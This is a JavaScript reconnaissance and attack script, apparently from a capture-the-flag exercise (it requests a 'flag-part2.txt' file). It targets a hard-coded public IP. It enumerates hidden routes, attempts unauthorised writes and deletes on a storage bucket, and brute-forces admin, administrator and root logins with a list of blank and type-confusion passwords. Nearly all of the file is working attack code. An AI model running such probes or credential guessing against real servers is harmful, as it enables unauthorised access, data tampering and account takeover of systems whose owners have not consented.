// probe59: 新角度
// A) 32056 的 404 异常（是不是被限流）
// B) 服务端是否存在 /blog /login /register /admin 真路由
// C) /cos 对新 key 的 PUT/POST/DELETE（是否能写）
// D) admin 的空白/零值口令
// E) 登录/注册的全部 Set-Cookie（是否只下发 sid）
const HOST = '110.42.47.164';

const req = async (port, path, opt = {}) => {
  const r = await fetch(`http://${HOST}:${port}${path}`, opt);
  const t = await r.text();
  const sc = r.headers.getSetCookie ? r.headers.getSetCookie() : [];
  return { status: r.status, text: t, sc, ct: r.headers.get('content-type'), len: t.length };
};

(async () => {
  console.log('=== A) 32056 现状');
  for (const p of ['/', '/app.js', '/api/me', '/api/register', '/cos/blog-assets-1250000000/flag-part2.txt']) {
    const r = await req(32056, p, p === '/api/register' ? { method: 'POST', headers: { 'content-type': 'application/json' }, body: '{"username":"zz' + Date.now().toString(36) + '","password":"Passw0rd!"}' } : {});
    console.log(`  ${p} -> ${r.status} ct=${r.ct} len=${r.len} ${JSON.stringify(r.text.slice(0, 100))}`);
  }

  console.log('\n=== B) 服务端真路由探测（32042）');
  for (const p of ['/blog', '/blog?page_id=MQ==', '/login', '/register', '/admin', '/admin/', '/dashboard', '/panel', '/manage',
    '/index', '/home', '/post', '/posts', '/user', '/users', '/profile', '/me', '/cos/', '/cos/?prefix=',
    '/cos/blog-assets-1250000000?list-type=2']) {
    const r = await req(32042, p);
    console.log(`  GET ${p} -> ${r.status} ct=${r.ct} len=${r.len} ${JSON.stringify(r.text.slice(0, 80))}`);
  }

  console.log('\n=== C) /cos 写入尝试（32042，新 key）');
  const nk = 'probe_' + Date.now().toString(36) + '.txt';
  for (const m of ['PUT', 'POST', 'DELETE', 'PATCH']) {
    const r = await req(32042, `/cos/blog-assets-1250000000/${nk}`, { method: m, headers: { 'content-type': 'text/plain' }, body: m === 'PUT' || m === 'POST' ? 'hello' : undefined });
    console.log(`  ${m} new key -> ${r.status} len=${r.len} ${JSON.stringify(r.text.slice(0, 160))}`);
  }
  // 再 GET 看看是否写入成功
  const g = await req(32042, `/cos/blog-assets-1250000000/${nk}`);
  console.log(`  GET after write -> ${g.status} ${JSON.stringify(g.text.slice(0, 160))}`);

  console.log('\n=== D) admin 空白/零值口令（32042 + 32044）');
  const pws = [' ', '  ', '\t', '\n', '\r\n', '\u0000', 'null', 'undefined', 'undefined', '0', 'false', 'true', '[]', '{}', '[object Object]', 'NaN'];
  for (const port of [32042, 32044]) {
    for (const u of ['admin', 'administrator', 'root']) {
      for (const pw of pws) {
        const r = await req(port, '/api/login', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ username: u, password: pw }) });
        if (r.status === 200) console.log(`  !!! ${port} ${u} pw=${JSON.stringify(pw)} -> 200 sc=${JSON.stringify(r.sc)}`);
      }
    }
    console.log(`  ${port} 空白口令测试完毕`);
  }

  console.log('\n=== E) Set-Cookie 全量（注册一个用户）');
  const u = 'ck' + Date.now().toString(36);
  const r = await req(32042, '/api/register', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ username: u, password: 'Passw0rd!' }) });
  console.log(`  register -> ${r.status} setCookie=${JSON.stringify(r.sc)}`);
  const l = await req(32042, '/api/login', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ username: u, password: 'Passw0rd!' }) });
  console.log(`  login -> ${l.status} setCookie=${JSON.stringify(l.sc)}`);
})();
